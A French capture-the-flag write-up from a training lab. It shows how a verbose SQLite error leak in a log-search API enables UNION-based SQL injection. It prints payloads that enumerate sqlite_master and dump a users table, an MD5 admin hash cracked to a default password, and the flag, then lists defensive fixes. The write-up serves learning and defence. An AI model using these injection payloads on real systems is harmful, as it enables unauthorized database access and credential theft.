# 📝 Write-up — Mishandling of Exceptional Conditions

|  |  |
| --- | --- |
| **Plateforme** | ZeroDay Academy |
| **Catégorie** | Mauvaise gestion des erreurs → fuite d'info (CWE-209 / CWE-703) → SQLi |
| **Difficulté** | — |
| **Date** | 2026 |
| **Flag** | `FLAG{3rr0r_l3aks_s3ns1t1v3_d4ta}` |

## 1. Énoncé

Application de gestion de logs :
- Dashboard : liste des logs, total d'erreurs, services en ligne, statut
- Barre de recherche → `GET /api/logs/search?q=...` → réponse JSON `{success, count, data}`
- Formulaire de login admin → `POST /api/auth/login`

## 2. Recon & analyse

| Élément | Requête | Observation |
| --- | --- | --- |
| Recherche logs | `GET /api/logs/search?q=teste` → 200 | `{"success":true,"count":0,"data":[]}` |
| Login (échec) | `POST /api/auth/login` → 401 | `{"error":"Invalid credentials"}` |
| Recherche `user` | `GET /api/logs/search?q=user` → 200 | retourne un log contenant un cookie de session |

Un `200` avec `count:0` ne veut pas dire « pas de faille » → on teste les caractères spéciaux.

## 3. Résolution

### Chemin 1 — Identifiants par défaut (le « facile »)

- Test de `admin` / `password123` → **succès**
- Récupération du cookie `session`
- Dashboard admin → bouton *« révéler le flag »* → flag obtenu

➡️ Faille réelle à part entière : **identifiants faibles / par défaut**. À signaler dans le rapport, même si un autre chemin existe.

### Chemin 2 — Leak d'erreur → Injection SQL (l'« intended »)

**1. Déclencher l'erreur** — injection d'un `'` dans la recherche → message verbeux qui fuite :
- Moteur : `SQLite3 (better-sqlite3 v9.4.3)`
- Requête exacte : `SELECT * FROM logs WHERE message LIKE '%'%'`
- `NODE_ENV: development`, `DB_PATH: :memory:`

➡️ Le contexte d'injection est offert : **à l'intérieur d'un `LIKE`, entre deux `%`**. La table `logs` fait **5 colonnes** (donc `UNION` sur 5 colonnes).

**2. Lister le schéma** (UNION-based) :
```sql
%' UNION SELECT 1, 2, 3, 4, sql FROM sqlite_master--
```
→ tables `logs`, `users (id, username, password_hash, role)`

**3. Dumper les utilisateurs** :
```sql
%' UNION SELECT id, username, password_hash, role, 'dump' FROM users--
```
→ `admin` / `482c811da5d5b4bc6d497ffa98491e38` / `admin`

**4. Casser le hash** → crackstation.net → MD5 → `password123` → login admin → flag.

## 4. Exploit & preuves

- **Amplificateur** : le leak d'erreur révèle moteur (SQLite / better-sqlite3), requête exacte et contexte d'injection → transforme une SQLi *aveugle* en SQLi facile.
- **Injection** : UNION-based sur 5 colonnes, schéma via `sqlite_master`.
- **Credentials** : `admin:482c811da5d5b4bc6d497ffa98491e38` (MD5 non salé) → `password123`.
- **Outils** : navigateur + DevTools (requêtes, cookies, codes 200/401/304), injection manuelle via la barre de recherche / le paramètre d'URL, crackstation.net.

## 5. Leçon à retenir

- **Mishandling of exceptional conditions** : une erreur non gérée renvoie au client des détails internes (stack trace, requête SQL, variables d'env).
- **Cause racine** : `NODE_ENV=development` sur une instance exposée. En dev, Express renvoie l'objet erreur complet ; la config de dev s'est retrouvée en « prod ». Ce qui aide le dev aide l'attaquant.
- **Insight clé** : le leak d'erreur n'est **pas** la faille finale, c'est l'**amplificateur** d'une SQLi aveugle.
- **3 failles empilées** : (1) fuite d'erreur, (2) injection SQL (concaténation), (3) identifiants faibles + MD5 non salé.
- **Astuces** : toujours injecter un `'` / `"` pour déclencher une erreur révélatrice ; lire les messages d'erreur (moteur, requête, contexte) ; documenter **tous** les chemins, pas seulement le premier.
- **Difficulté rencontrée** : le chemin `admin/password123` semblait « trop simple » → m'a poussé vers la SQLi. Les deux comptent, on documente tout.

## 6. Défense / DevSecOps *(en cours — à compléter ensemble)*

- **Fuite d'erreur** : logger les détails côté serveur, renvoyer un message générique au client, `NODE_ENV=production`. *(à détailler)*
- **SQLi** : requêtes paramétrées / prepared statements. *(à détailler)*
- **Identifiants** : pas de creds par défaut, hash fort salé (bcrypt/argon2), politique de mot de passe. *(à détailler)*
